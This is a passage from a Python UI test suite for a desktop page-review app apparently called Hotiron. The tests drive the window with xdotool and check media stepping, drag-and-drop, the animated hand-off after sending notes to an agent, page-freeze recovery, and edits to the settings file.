        srv = socket.socket(socket.AF_UNIX); srv.bind(str(d / "ctl-5.sock")); srv.listen(4); self.addCleanup(srv.close)
        def serve():
            while True:
                try: c, _ = srv.accept()
                except OSError: return
                with c: c.sendall(b"ok 5 5\n" if c.makefile().readline().startswith("whoami") else json.dumps(says[0]).encode() + b"\n")
        threading.Thread(target=serve, daemon=True).start()
        db = sqlite3.connect(self.r.dir / "state/hotiron/stack.db", timeout=10, isolation_level=None); self.addCleanup(db.close)
        db.execute("insert into sends(page,text,made,state,via,dest) values(1,'late words',1,'queued','k',?)", (json.dumps({"window": "5", "session": "c", "pane": "", "title": "", "path": "/x", "agent": ""}),))
        self.r.xdo("search", "--name", "^Hotiron$", "windowfocus"); self.r.key("ctrl+q"); self.r.until(lambda: call("started", str(mine[0])) == "no", 10, "the window closing")
        time.sleep(4); self.assertEqual(db.execute("select state from sends").fetchone()[0], "queued")
        says[0] = {"state": "refused", "code": "gone"}; self.r.until(lambda: db.execute("select state from sends").fetchone()[0] == "held", 10, "the late refusal")

    def test_square_brackets_step_a_film_a_frame(self):
        d = self.r.dir / "pages"
        subprocess.run(["ffmpeg", "-v", "error", "-f", "lavfi", "-i", "testsrc=d=10:s=640x360:r=25", "-c:v", "libx264", "-pix_fmt", "yuv420p", d / "film.mp4"], check=True)
        page = self.r.page("film.html", PLAIN + "<video id=v controls preload=auto src=film.mp4 style='width:60%'></video>")
        self.r.start("open", page); self.up(page)
        js = lambda code: self.r.js(code, page.name)
        self.r.until(lambda: js("document.querySelector('#v').readyState >= 1"), 10, "the film's length")
        js("document.querySelector('#v').currentTime = 4"); js("document.querySelector('#v').focus()")
        at = lambda: js("document.querySelector('#v').currentTime")
        self.r.key("bracketleft"); self.r.until(lambda: abs(at() - (4 - 1 / 30)) < .01, 3, "a frame back")
        self.r.key("bracketright", "bracketright"); self.r.until(lambda: abs(at() - (4 + 1 / 30)) < .01, 3, "two frames on")
        self.assertTrue(js("document.querySelector('#v').paused"))
        self.assertEqual(self.r.complaints(), [])

    def test_comma_and_full_stop_walk_the_pictures_and_films_of_the_page(self):
        d = self.r.dir / "pages"
        for name, colour in (("a", "#c02020"), ("b", "#20a020"), ("c", "#2040d0")):
            subprocess.run(["magick", "-size", "900x600", "xc:" + colour, d / f"{name}.png"], check=True)
        subprocess.run(["ffmpeg", "-v", "error", "-f", "lavfi", "-i", "testsrc=d=10:s=640x360:r=25", "-c:v", "libx264", "-pix_fmt", "yuv420p", d / "film.mp4"], check=True)
        page = self.r.page("gallery.html", "<!doctype html><title>Gallery</title><style>body{margin:40px}img,video{width:300px;display:block;margin:60px 0}</style>"
                           "<p>Words</p><img id=a src=a.png><img id=b src=b.png><video id=f controls preload=auto src=film.mp4></video><img id=c src=c.png><p style='height:1200px'>")
        self.r.start("open", page); self.up(page)
        js = lambda code: self.r.js(code, page.name)
        self.r.until(lambda: js("document.querySelector('#f').readyState >= 1"), 10, "the film")
        middle = lambda: self.r.pixel(540, 750)
        near = lambda want: (lambda got: len(got) == 6 and max(abs(int(got[i:i + 2], 16) - int(want[i + 1:i + 3], 16)) for i in (0, 2, 4)) < 40)(middle())
        hidden = lambda el: js(f"getComputedStyle(document.getElementById('{el}')).opacity") == "0"
        def showing(el, colour):
            self.r.until(lambda: near(colour) and hidden(el), 6, f"{el} over the window")
            self.assertFalse(js("!!document.fullscreenElement"))
        def film():
            self.r.until(lambda: js("document.fullscreenElement && document.fullscreenElement.id") == "f", 6, "the film on the whole screen")
        self.r.click(*self.r.where("#a", page.name)); showing("a", "#c02020"); time.sleep(.4)
        self.r.key("period"); showing("b", "#20a020"); self.assertFalse(hidden("a"), "the picture before is back in its page"); time.sleep(.4)
        time.sleep(6.5)  # the page may fill the screen only at a press made in it, and a press counts for five seconds
        self.r.key("period"); film(); time.sleep(.6)
        self.r.key("period"); showing("c", "#2040d0"); time.sleep(.4)
        self.r.key("comma"); film(); time.sleep(.6)
        self.r.key("Escape"); self.r.until(lambda: not js("!!document.fullscreenElement"), 5, "back in the page")
        self.assertEqual(self.r.complaints(), [])

    def test_a_picture_fills_the_window_and_goes_back(self):
        page = self.r.page("pics.html", "<!doctype html><title>Pics</title><style>body{margin:40px}img{width:300px}</style><p>Words</p><img id=a src=a.png><p><a href='#x'><img id=linked src=a.png></a><svg id=d width=420 height=160 style='color:#b00'><rect width=420 height=160 fill=currentColor opacity=.4 /><text x=20 y=90 font-size=40>Rain</text></svg><p style='height:1600px'>")
        subprocess.run(["magick", "-size", "1200x800", "gradient:#d04020-#2040d0", self.r.dir / "pages/a.png"], check=True)
        self.r.start("open", page); self.up(page); time.sleep(.6)
        blue = lambda: self.r.pixel(540, 1010); plain = blue()
        self.r.click(*self.r.where("#a", page.name)); self.r.until(lambda: blue() != plain, 5, "the picture over the window"); time.sleep(.5)
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "zoomed.png")
        before = page.read_bytes(); self.r.click(540, 750); self.r.until(lambda: blue() == plain, 5, "the page again")
        self.r.until(lambda: self.r.js("getComputedStyle(document.getElementById('a')).opacity", page.name) == "1", 4, "the picture back on its page")
        self.r.click(*self.r.where("#linked", page.name)); time.sleep(.8); self.assertEqual(blue(), plain, "a picture that is a link is a link")
        self.r.where("#d", page.name); self.r.key("Escape"); self.r.key("Return"); self.r.js("scrollTo(0,250)", page.name); time.sleep(.4); self.r.key("z"); self.r.until(lambda: list((self.r.dir / "state/hotiron/carried").glob("*.png")), 6, "the drawing as a picture"); time.sleep(.8)
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "zoomed-drawing.png")
        self.r.key("Escape"); self.assertEqual(page.read_bytes(), before); self.assertEqual(self.r.complaints(), [])

    def test_pictures_films_and_sounds_are_dragged_into_another_program(self):
        d = self.r.dir / "pages"; subprocess.run(["magick", "-size", "600x400", "xc:#804020", d / "a b.png"], check=True); (d / "s.mp3").write_bytes(b"ID3"); (d / "f.mp4").write_bytes(b"x")
        page = self.r.page("pics.html", "<!doctype html><title>Pics</title><style>body{margin:60px}img,video,audio{width:300px;display:block;margin:40px 0}video{height:200px;background:#123}</style><img id=a src='a b.png'><img id=in src='data:image/gif;base64,R0lGODlhAQABAIAAAP8AAP///yH5BAAAAAAALAAAAAABAAEAAAICRAEAOw==' style='height:120px'><video id=f controls src=f.mp4></video><audio id=s controls src=s.mp3></audio>")
        (self.r.dir / "drop.qml").write_text('import QtQuick\nimport QtQuick.Window\nWindow { visible: true; x: 700; y: 900; width: 360; height: 500; title: "Target"; color: "#335"; flags: Qt.X11BypassWindowManagerHint; DropArea { anchors.fill: parent; onEntered: function(e) { e.accept(Qt.CopyAction) } onDropped: function(e) { console.log("GOT " + e.urls.join(" ")); e.accept(Qt.CopyAction) } } }')
        self.r.start("open", page); self.up(page)
        out = self.r.dir / "dropped"; t = subprocess.Popen(["/usr/lib/qt6/bin/qml", self.r.dir / "drop.qml"], env={**self.r.env, "QT_FORCE_STDERR_LOGGING": "1"}, stdout=open(out, "w"), stderr=subprocess.STDOUT); self.addCleanup(t.wait); self.addCleanup(t.kill); time.sleep(2.5)
        def pull(sel, wants, chip=False):
            x, y = self.r.where(sel, page.name); self.r.xdo("mousemove", str(int(x)), str(int(y))); time.sleep(.4)
            if chip:
                r = self.r.js(f"(()=>{{const r=document.querySelector({json.dumps(sel)}).getBoundingClientRect();return [r.x,r.y]}})()", page.name); x, y = r[0] + (14 if sel == "#s" else 25), r[1] + self.r.top(page.name) - (14 if sel == "#s" else -22)
                self.r.xdo("mousemove", str(int(x)), str(int(y))); time.sleep(.3)
            self.r.xdo("mousedown", "1"); time.sleep(.3)
            for i in range(1, 9): self.r.xdo("mousemove", str(int(x + (880 - x) * i / 8)), str(int(y + (1200 - y) * i / 8))); time.sleep(.12)
            time.sleep(.3); self.r.xdo("mousemove", "884", "1204"); time.sleep(.2); self.r.xdo("mouseup", "1")
            self.r.until(lambda: re.search(wants, out.read_text()), 6, f"{sel} in the other program")
        pull("#a", r"GOT file://.*/pages/a( |%20)b\.png"); pull("#in", r"GOT file://.*/carried/pics-[0-9a-f]{8}\.gif"); pull("#f", r"/pages/f\.mp4"); pull("#s", r"/pages/s\.mp3", chip=True)
        self.assertEqual(self.r.complaints(), [])

    def test_called_up_it_shows_the_newest_page_unless_you_are_writing(self):
        a = self.r.page("a.html", PLAIN.replace("Seeds", "Aaa")); self.r.cli("add", a); time.sleep(.1)
        b = self.r.page("b.html", PLAIN.replace("Seeds", "Bbb")); self.r.cli("add", b); self.r.start(); self.up(b)
        self.r.cli("open", a); self.up(a); self.r.cli(); self.up(b)
        c = self.r.page("c.html", PLAIN.replace("Seeds", "Ccc")); self.r.cli("add", c); self.r.key("ctrl+Return"); time.sleep(.4); self.r.type("half a"); self.r.cli(); time.sleep(1.2); self.r.type(" note"); self.r.key("ctrl+Return")
        self.r.until(lambda: words(b) == ["half a note"], 6, "the note, not interrupted"); self.r.cli(); self.up(c)

    def test_tab_starts_from_what_is_on_screen(self):
        long = "<!doctype html><title>Long</title>" + "".join(f'<p style="height:260px" id=p{i}>Passage {i}</p>' for i in range(30))
        a = self.r.page("long.html", long); self.r.cli("add", a); self.r.start(); self.up(a)
        seen = "(()=>{const on=[...document.querySelectorAll('p')].filter(p=>p.getAnimations().length)[0];if(!on)return null;const r=on.getBoundingClientRect();return [+on.id.slice(1),r.top>=-1&&r.bottom<=innerHeight+1]})()"
        marked = lambda: self.r.js(seen, a.name)
        self.r.key("Tab"); time.sleep(.5); first = marked(); self.assertTrue(first[1], first)
        self.r.key("Tab"); time.sleep(.5); self.assertEqual(marked()[0], first[0] + 1, "the next one")
        # scrolled until the marked one only peeks in at the top, then until it is far away
        for to in (f"document.querySelector('#p{first[0] + 1}').offsetTop+200", "5200"):
            self.r.js(f"scrollTo({{top:{to},behavior:'instant'}})", a.name); time.sleep(.3)
            here = self.r.js("+document.elementsFromPoint(200,innerHeight*.36).find(e=>e.tagName==='P').id.slice(1)", a.name)
            self.r.key("Tab"); time.sleep(.6); self.assertEqual(marked(), [here, True], "what is on screen, not what was marked before")
        self.assertEqual(self.r.complaints(), [])

    def test_a_card_wears_its_own_colour_and_the_open_one_lends_it_to_the_line(self):
        a, b = self.r.page("a.html", PLAIN), self.r.page("b.html", PLAIN.replace("Seeds", "Beds")); self.r.cli("add", a); self.r.cli("add", b)
        db = sqlite3.connect(self.r.dir / "state/hotiron/stack.db"); db.execute("update pages set changed=? where path=?", (time.time() - 9 * 3600, str(a))); db.commit(); db.close()
        self.r.start("open", b); self.up(b); time.sleep(.6)
        at = lambda: tuple(int(self.r.pixel(12, 700)[i:i + 2], 16) for i in (0, 2, 4))  # the line, down the left of the page
        fresh = at(); self.r.cli("open", a); self.up(a); time.sleep(.6); old = at()
        self.assertGreater(fresh[1], old[1] + 60, f"a fresh page is pale and an old one a deep orange: {fresh} {old}"); self.assertGreater(old[0], 120, "the line is never too dark to see")
        # the list loads again with the open card where it was: the line stays on that one, the second
        self.r.key("ctrl+Return"); time.sleep(.4); self.r.type("Noted"); self.r.key("ctrl+Return"); self.r.until(lambda: words(a) == ["Noted"], 6, "the note"); time.sleep(1)
        self.assertEqual([x for x in (120, 354) if int(self.r.pixel(x, 88)[:2], 16) > 100], [354], "the line runs over the open card")
        self.assertEqual(self.r.complaints(), [])

    def test_the_open_card_stays_in_view_and_joined_as_the_window_changes_shape(self):
        pages = [self.r.page(f"f{i % 3}/p{i}.html", PLAIN.replace("Seeds", f"Page {i}")) for i in range(9)]
        for p in pages: self.r.cli("add", p); time.sleep(.05)
        self.r.start("open", pages[2]); self.up(pages[2])
        w = self.r.xdo("search", "--name", "^Hotiron$").split()[-1]
        for size in ("1056 555", "1056 928", "1056 555"):
            self.r.xdo("windowsize", w, *size.split()); time.sleep(2)
        self.r.key("Escape"); time.sleep(.5)
        for _ in range(2): self.r.key("Down"); time.sleep(1)
        # the open card is drawn, and the line meets it: its left edge is lit somewhere down the spine
        lit = [y for y in range(90, 540, 6) if int(self.r.pixel(17, y)[:2], 16) > 120]
        self.assertTrue(lit, "the line runs down the open card's edge")
        self.assertEqual(self.r.complaints(), [], "no binding loop as the window changes shape")

    def test_in_a_wide_window_the_band_runs_over_the_page_and_the_name_has_its_own_room(self):
        self.r.stop(); self.r = Rig("1577x951"); self.addCleanup(self.r.stop)
        pages = [self.r.page(f"{d}/{d}.html", PLAIN.replace("Seeds", d)) for d in ("allotment", "winter-shed", "garden-beds")]
        for p in pages: self.r.cli("add", p); time.sleep(.05)
        self.r.start("open", pages[-1]); self.up(pages[-1])
        name = lambda: [self.r.pixel(x, 24) for x in range(16, 146, 5)]
        lit = lambda y: int(self.r.pixel(900, y)[:2], 16) > 120
        self.assertTrue(any(lit(y) for y in (47, 48)), "the page's line starts under the band"); self.assertFalse(any(lit(y) for y in (11, 12, 13)), "and not beside it")
        before = name(); self.r.key("ctrl+plus", "ctrl+plus"); time.sleep(.8)
        self.assertEqual(name(), before, "the reset button stays off the name")
        # the projects stand over the page, past the cards' edge, and are pressed there: only that project's card is left
        second = lambda: max(int(self.r.pixel(100, y)[:2], 16) for y in (172, 173)) > 60  # the second card's top edge
        self.assertTrue(second(), "three cards down the left")
        self.r.click(580, 24); self.r.until(lambda: not second(), 5, "the one project's cards")
        self.assertEqual(self.r.complaints(), [])

    def test_the_frame_grows_and_shrinks_and_the_page_keeps_its_own_size(self):
        a = self.r.page("a.html", PLAIN); self.r.cli("add", a, "--ask", "Which one?"); self.r.start("open", a); self.up(a)
        width = int(self.r.size.split("x")[0])
        row = lambda: [self.r.pixel(x, 24) for x in range(8, width - 8, 12)]  # across the name and the find button
        before = row()
        self.r.xdo("key", "alt+minus"); self.r.xdo("key", "alt+minus"); time.sleep(.8)
        self.assertNotEqual(row(), before, "the frame is drawn smaller")
        self.r.xdo("key", "alt+0"); time.sleep(.8)
        self.assertEqual(row(), before, "and back as it was")
        self.assertEqual(self.r.complaints(), [])

    def test_a_control_explains_itself_on_a_short_rest_and_goes_when_left(self):
        a = self.r.page("a.html", PLAIN); self.r.cli("add", a, "--ask", "Which one?"); self.r.start("open", a); self.up(a)
        width = int(self.r.size.split("x")[0])
        # the pin button is the first pill on the page's own bar, left of done and the send button
        y = self.r.top(a.name) - 28
        spot = lambda: (self.r.pixel(width - 300, y + 60), self.r.pixel(width - 300, y - 60))  # it opens above, or below when there is no room
        self.r.xdo("mousemove", "20", str(int(self.r.size.split("x")[1]) - 20)); time.sleep(.6); before = spot()
        for x in range(width - 420, width - 180, 6):  # along the bar until a tooltip opens
            self.r.xdo("mousemove", str(x), str(y)); time.sleep(.05)
            if spot() != before: break
        time.sleep(.6); self.assertNotEqual(spot(), before, "a tooltip opened over the page")
        self.r.xdo("mousemove", "20", str(int(self.r.size.split("x")[1]) - 20)); time.sleep(.3)
        self.assertEqual(spot(), before, "and it went at once")
        self.assertEqual(self.r.complaints(), [])

    def test_a_page_is_pinned_for_later(self):
        a, b = self.r.page("a.html", PLAIN.replace("Seeds", "Aaa")), self.r.page("b.html", PLAIN.replace("Seeds", "Bbb"))
        self.r.cli("add", a); self.r.cli("add", b); self.r.start("open", b); self.up(b); self.r.key("ctrl+p")
        bar = lambda: json.loads((self.r.dir / "state/hotiron/bar.json").read_text())["waiting"]
        self.r.until(lambda: bar() == 1, 5, "one fewer waiting"); self.up(a); self.assertRegex(self.r.cli("list"), r"pinned +.*\n +.*b\.html")
        self.r.cli("add", b, "--ask", "Look again"); self.assertEqual(bar(), 1, "its agent can't put it back in the line")
        self.r.key("Escape"); self.r.key("Tab"); self.up(b); self.r.key("p")  # Pinned is the next pile; self.r.until(lambda: bar() == 2, 5, "back in the line")

    def test_a_window_the_graphics_card_turns_down_ends_and_says_so(self):
        # Asking Qt for Direct3D on Linux fails the way a full graphics card does: no surface to draw on.
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page)
        r = subprocess.run([ROOT / "bin/hotiron", "open", page], env={**self.r.env, "QSG_RHI_BACKEND": "d3d11", "QSG_RENDER_LOOP": "threaded"},
                           capture_output=True, text=True, timeout=60)
        self.assertEqual(r.returncode, 1, r.stderr)
        self.assertIn("notify-send -a Hotiron Hotiron could not draw its window", self.r.actions())
        # Nothing is left holding the place, so the next open brings a window that works.
        self.r.start("open", page); self.up(page)

    def test_a_page_left_behind_falls_silent(self):
        subprocess.run(["ffmpeg", "-v", "error", "-f", "lavfi", "-i", "sine=d=60", self.r.dir / "pages/a.wav"], check=True)
        page = self.r.page("song.html", PLAIN + "<audio id=a src=a.wav controls></audio>"); other = self.r.page("beds.html", PLAIN.replace("Seeds", "Beds"))
        self.r.cli("add", other); self.r.start("open", page); self.up(page); self.r.click(600, 1200); self.r.until(lambda: self.r.js("navigator.userActivation.hasBeenActive", page.name), 10, "the click")
        self.r.js("document.querySelector('#a').play()", page.name); self.assertFalse(self.r.js("document.querySelector('#a').paused", page.name))
        self.r.key("ctrl+Tab"); self.up(other); time.sleep(.6); self.r.key("alt+Left"); time.sleep(1)
        self.assertTrue(self.r.js("document.querySelector('#a').paused", page.name))

    # A page can stop drawing while its window is away and not start again when the window comes back: it shows its last
    # picture and won't scroll. The rig can't make the engine do that by itself, so it tells the engine to freeze the page
    # over the debugging port, which leaves the page in the same state: no frames, and the window none the wiser.
    def cdp(self, page, method, params):
        tab = next(t for t in json.load(urllib.request.urlopen(f"http://127.0.0.1:{self.r.port}/json")) if t["type"] == "page" and page.name in t["url"])
        subprocess.run(["node", "-e", "const w=new WebSocket(process.argv[1]);w.onopen=()=>w.send(JSON.stringify({id:1,method:process.argv[2],params:JSON.parse(process.argv[3])}));"
                        "w.onmessage=m=>{if(JSON.parse(m.data).id===1)w.close()}", tab["webSocketDebuggerUrl"], method, json.dumps(params)], check=True, timeout=20)

    def drawing(self, page):
        frame = "(()=>{window.drawn=window.drawn||0;requestAnimationFrame(()=>drawn++);return drawn})()"
        self.r.js(frame, page.name); time.sleep(.4); a = self.r.js(frame, page.name); time.sleep(.4)
        return a is not None and (self.r.js(frame, page.name) or 0) > a

    def away_and_back(self, seconds):
        w = self.r.xdo("search", "--name", "^Hotiron$").split()[-1]
        self.r.xdo("windowunmap", w); time.sleep(seconds); self.r.xdo("windowmap", w); time.sleep(.3); self.r.xdo("windowfocus", w)

    def test_a_page_that_stopped_drawing_while_the_window_was_away_is_woken_when_it_comes_back(self):
        page = self.r.page("rows.html", PLAIN + "".join(f"<p>Row {i}</p>" for i in range(200))); self.r.cli("add", page); self.r.start("open", page); self.up(page)
        self.assertTrue(self.drawing(page))
        w = self.r.xdo("search", "--name", "^Hotiron$").split()[-1]
        self.r.xdo("windowunmap", w); time.sleep(.5)
        self.cdp(page, "Page.setWebLifecycleState", {"state": "frozen"}); time.sleep(1.5)
        self.r.xdo("windowmap", w); time.sleep(.3); self.r.xdo("windowfocus", w)
        self.r.until(lambda: self.drawing(page), 5, "the page drawing again")
        self.r.xdo("mousemove", "540", "800"); self.r.xdo("click", "5"); self.r.xdo("click", "5")
        self.r.until(lambda: self.r.js("scrollY", page.name) > 0, 3, "the page scrolling")
        self.assertIn("drew nothing for a second", self.r.log()); self.r.until(lambda: "is drawing again" in self.r.log(), 3, "word that it draws again")
        self.assertEqual(self.r.complaints(), [])

    def test_a_page_that_wont_draw_even_woken_is_opened_again_with_a_half_typed_note(self):
        page = self.r.page("seeds.html", PLAIN); self.r.cli("add", page); self.r.start("open", page); self.up(page)
        self.r.click(*self.r.where("p", page.name))
        left = self.r.js("document.querySelector('p').getBoundingClientRect().x", page.name)
        top = self.r.js("document.querySelector('p').getBoundingClientRect().y", page.name)
        self.r.click(left - 18, top + self.r.top(page.name) + 10); self.r.type("Half typed"); time.sleep(.5)
        drafts = "Object.keys(localStorage).filter(k => k.startsWith('hotiron-draft:')).map(k => localStorage.getItem(k)).join('|')"
        self.assertEqual(self.r.js(drafts, page.name), "Half typed")
        self.r.js("window.before = 1; setTimeout(() => { const t = Date.now() + 6000; while (Date.now() < t); }, 0); 1", page.name)  # nothing in the page runs for six seconds
        self.away_and_back(.5)
        self.r.until(lambda: "loading it again" in self.r.log(), 8, "the page loaded again")
        self.r.until(lambda: self.r.js("document.readyState", page.name) == "complete" and self.r.js("window.before", page.name) is None, 15, "the page anew")
        self.r.until(lambda: self.drawing(page), 5, "the page drawing")
        self.assertEqual(self.r.js(drafts, page.name), "Half typed", "the note being typed is as it was left")
        self.assertEqual(self.r.complaints(), [])


class Strike(unittest.TestCase):
    """A send an agent took closes the page and opens the next one that needs you, after a strike as long as the settings say."""
    def setUp(self):
        self.r = Rig(); self.addCleanup(self.r.stop)

    def up(self, page):
        Window.up(self, page)

    def ready(self, strike, listen=True, wait=True):
        home = self.r.dir / "state/hotiron"; home.mkdir(parents=True, exist_ok=True)
        (home / "window.ini").write_text(f"[General]\nstrike={strike}\n")
        older, page = self.r.page("older.html", PLAIN.replace("Seeds", "Older")), self.r.page("seeds.html", PLAIN)
        self.r.cli("add", older); time.sleep(1.1)
        agent = self.r.listen("add", page, "--wait", **CLAUDE) if listen else None
        if agent: self.addCleanup(agent.wait); self.addCleanup(agent.kill)
        else: self.r.cli("add", page)
        time.sleep(1); self.r.start("open", page); self.up(page)
        Window.note(self, page, "p", "Peas first")
        if wait: self.r.until(lambda: words(page) == ["Peas first"], 5, "the note in the file")
        return older, page, agent

    def test_a_brief_sent_straight_after_its_note_moves_on_after_the_strike(self):
        # Parker, 2026-12-17: Ctrl+Enter on a brief's note, Ctrl+Shift+Enter at once; the agent took it, the page stayed.
        home = self.r.dir / "state/hotiron"; home.mkdir(parents=True, exist_ok=True)
        (home / "window.ini").write_text("[General]\nstrike=2000\n")
        older = self.r.page("older.html", PLAIN.replace("Seeds", "Older")); self.r.cli("add", older); time.sleep(1.1)
        page = self.r.page("brief.html", copy=PAGES / "brief.html")
        agent = self.r.listen("add", page, "--wait", **CLAUDE); self.addCleanup(agent.wait); self.addCleanup(agent.kill)
        time.sleep(1); self.r.start("open", page); self.up(page)
        self.r.click(*self.r.where("#sec-finding .note-btn", page.name))
        self.r.type("What about the east side"); self.r.key("ctrl+Return"); self.r.key("ctrl+shift+Return"); sent = time.time()
        out, _ = agent.communicate(timeout=12); self.assertIn("What about the east side", out)
        self.r.until(lambda: self.on(older), 8, "the next page that needs you, after the strike")
        self.assertGreater(time.time() - sent, 1.5)
        self.assertEqual(self.r.complaints(), [])

    def test_a_send_straight_after_a_note_still_sends_it(self):
        # Ctrl+Enter then Ctrl+Shift+Enter at once: the window's count of unsent notes hasn't caught up with
        # the page's own save yet, and that must not stop the send. The desk waits for the file itself.
        older, page, agent = self.ready(0, wait=False)
        self.r.key("ctrl+shift+Return")
        out, _ = agent.communicate(timeout=10); self.assertIn("Peas first", out)
        self.r.until(lambda: self.on(older), 6, "the next page that needs you")
        self.assertEqual(self.r.complaints(), [])

    def on(self, page):
        return self.r.js("document.visibilityState", page.name) == "visible"

    def test_a_send_an_agent_took_closes_the_page_labels_it_and_opens_the_next(self):
        older, page, agent = self.ready(2000)
        self.r.key("ctrl+shift+Return"); sent = time.time()
        out, _ = agent.communicate(timeout=10); self.assertIn("Peas first", out)
        time.sleep(.8)
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "strike.png")
        self.assertTrue(self.on(page), "the strike plays over the page it sent")
        self.r.until(lambda: self.on(older), 6, "the next page that needs you"); took = time.time() - sent
        self.assertGreater(took, 1.8); self.assertLess(took, 5)
        if os.environ.get("SHOTS"): time.sleep(.6); self.r.shot(Path(os.environ["SHOTS"]) / "next.png")
        self.assertRegex(label(page) or "", r"^sent to Claude, 1 note, \d{4}-\d\d-\d\d \d\d:\d\d UTC$")
        self.assertRegex(self.r.cli("list"), r"sent +.*\n +.*seeds\.html")
        self.assertEqual(self.r.complaints(), [])

    def test_with_no_strike_the_next_page_opens_at_once(self):
        older, page, agent = self.ready(0)
        self.r.key("ctrl+shift+Return"); sent = time.time()
        self.r.until(lambda: self.on(older), 4, "the next page"); self.assertLess(time.time() - sent, 2.5)
        self.assertIsNotNone(label(page)); self.assertEqual(self.r.complaints(), [])

    def test_esc_during_the_strike_stays_on_the_page(self):
        older, page, agent = self.ready(5000)
        self.r.key("ctrl+shift+Return"); agent.communicate(timeout=10); time.sleep(.5); self.r.key("Escape")
        time.sleep(6); self.assertTrue(self.on(page), "Esc keeps the page"); self.assertFalse(self.on(older))
        self.assertIsNotNone(label(page), "it was sent all the same")

    def test_a_click_behind_the_strike_does_not_keep_the_page(self):
        # Parker, 2026-12-17: a brief sent and taken stayed open, the strike card gone. A click anywhere on the dimmed
        # page behind the strike used to mean "stay here", so a stray click undid the move-on without a word.
        older, page, agent = self.ready(3000)
        self.r.key("ctrl+shift+Return"); agent.communicate(timeout=10); time.sleep(.6)
        w, h = map(int, self.r.size.split("x")); self.r.click(w * 0.8, h - 90)
        self.r.until(lambda: self.on(older), 6, "the next page, the click notwithstanding")
        self.assertEqual(self.r.complaints(), [])

    def test_a_send_nobody_took_stays_until_you_go(self):
        older, page, _ = self.ready(700, listen=False)
        self.r.key("ctrl+shift+Return"); self.r.until(lambda: "wl-copy" in self.r.actions(), 5, "the clipboard")
        time.sleep(2.5)
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "not-delivered.png")
        self.assertTrue(self.on(page), "never said delivered, never closed"); self.assertIsNone(label(page), "never labelled sent")
        self.r.key("Escape"); time.sleep(.6); self.assertTrue(self.on(page))
        self.assertEqual(self.r.complaints(), [])


class Settings(unittest.TestCase):
    PAPER = 540, 1100  # white paper while nothing is over the page; the bars above it are the colour of the book itself

    def setUp(self):
        self.r = Rig(); self.addCleanup(self.r.stop)
        self.page = self.r.page("seeds.html", PLAIN); self.r.cli("add", self.page); self.r.start("open", self.page); Window.up(self, self.page)

    def test_f1_finds_a_key_as_you_type_and_esc_clears_then_closes(self):
        low = lambda: self.r.pixel(540, 700)  # far down the card while it lists every key; under it once the list is short
        plain = low()
        self.r.key("F1"); self.r.until(lambda: low() != plain, 4, "the keys card"); full = low()
        self.r.type("cpy nts"); self.r.until(lambda: low() != full, 4, "the list narrowed to what was typed")
        if os.environ.get("SHOTS"): self.r.shot(Path(os.environ["SHOTS"]) / "keys-search.png")
        self.r.key("Escape"); self.r.until(lambda: low() == full, 4, "every key again, the card still open")
        self.r.key("Escape"); self.r.until(lambda: low() == plain, 4, "the card closed")
        self.assertEqual(self.r.complaints(), [])

    def test_the_settings_open_from_the_name_at_the_top_left_and_from_the_cog_on_the_keys_card(self):
        ini = lambda: (self.r.dir / "state/hotiron/window.ini").read_text() if (self.r.dir / "state/hotiron/window.ini").exists() else ""
        spot = lambda: self.r.pixel(*self.PAPER); plain = spot()
        self.r.click(60, 22); self.r.until(lambda: spot() != plain, 4, "the book, from HOTIRON")
        self.r.key("Right", "Left"); self.r.until(lambda: "strike=" in ini(), 6, "a key in the book it opened")  # it opens on the spine; → steps in at the strike
        self.r.key("Escape", "Escape"); self.r.until(lambda: spot() == plain, 4, "the book closed")
        conf = self.r.dir / "config/hotiron/config.toml"
        self.r.key("F1"); self.r.until(lambda: spot() != plain, 4, "the keys card"); time.sleep(.3)
        self.r.click(849, 58); time.sleep(.6)  # the cog, at the card's top right
        self.r.type("opns on"); time.sleep(.4); self.r.key("Return"); time.sleep(.4); self.r.key("Right")  # only the book does this
        self.r.until(lambda: 'screen = "here"' in conf.read_text(), 5, "the book, from the cog on the keys card")
        self.assertEqual(self.r.complaints(), [])

    def test_the_settings_book_sets_how_the_strike_plays_in_config_toml(self):
        conf = self.r.dir / "config/hotiron/config.toml"; conf.write_text("# mine\n[strike]\non = false\n[later]\nx = 1\n")
        spot = lambda: self.r.pixel(*self.PAPER); plain = spot()
        self.r.key("ctrl+comma"); self.r.until(lambda: spot() != plain, 4, "the book"); time.sleep(.5)
        # Sending: the strike's length, where notes go when their agent can't take them, then every [strike] setting: on,
        # words, style, look, hold, clunks, strikes, swing, gap, gone, rebuild, pace, tilt, shake, sparks, flash. It opens on the spine; → steps in.
        self.r.key("Right", *["Down"] * 3, "Left"); self.r.until(lambda: "words = false" in conf.read_text(), 6, "no words after the smash")
        self.r.key("Down", "Right"); self.r.until(lambda: 'style = "glow"' in conf.read_text(), 6, "the glowing word")
        self.r.key("Down", "Down", "Left"); self.r.until(lambda: "hold = 2.0" in conf.read_text(), 6, "the word for less time")
        self.r.key("Down", "Left"); self.r.until(lambda: "clunks = 3" in conf.read_text(), 6, "one clunk fewer")
        self.r.key(*["Down"] * 6, "Right"); self.r.until(lambda: "pace = 1.64" in conf.read_text(), 6, "a faster strike")
        self.r.key("Return"); self.r.until(lambda: "pace = 1.54" in conf.read_text(), 6, "the pace as tuned")
        self.r.key("Down", "Right"); self.r.until(lambda: "tilt = 31" in conf.read_text(), 6, "the window lying further back")
        self.assertEqual(conf.read_text(), '# mine\n[strike]\ntilt = 31\npace = 1.54\nclunks = 3\nhold = 2.0\nstyle = "glow"\nwords = false\non = false\n[later]\nx = 1\n', "nothing else in the file moves")
        self.r.key("Escape", "Escape"); self.r.until(lambda: spot() == plain, 4, "the book closed")
        self.assertEqual(self.r.complaints(), [])

    def test_the_settings_book_turns_its_pages_finds_a_setting_and_keeps_each_where_it_was_kept(self):
        conf = self.r.dir / "config/hotiron/config.toml"; conf.write_text("# mine\n[later]\nx = 1\n[strike]\non = false\n")  # the rig keeps the 3D strike off
        ini = lambda: (self.r.dir / "state/hotiron/window.ini").read_text() if (self.r.dir / "state/hotiron/window.ini").exists() else ""
        spot = lambda: self.r.pixel(*self.PAPER); plain = spot()
        self.r.key("ctrl+comma"); self.r.until(lambda: spot() != plain, 4, "the book"); time.sleep(.5)
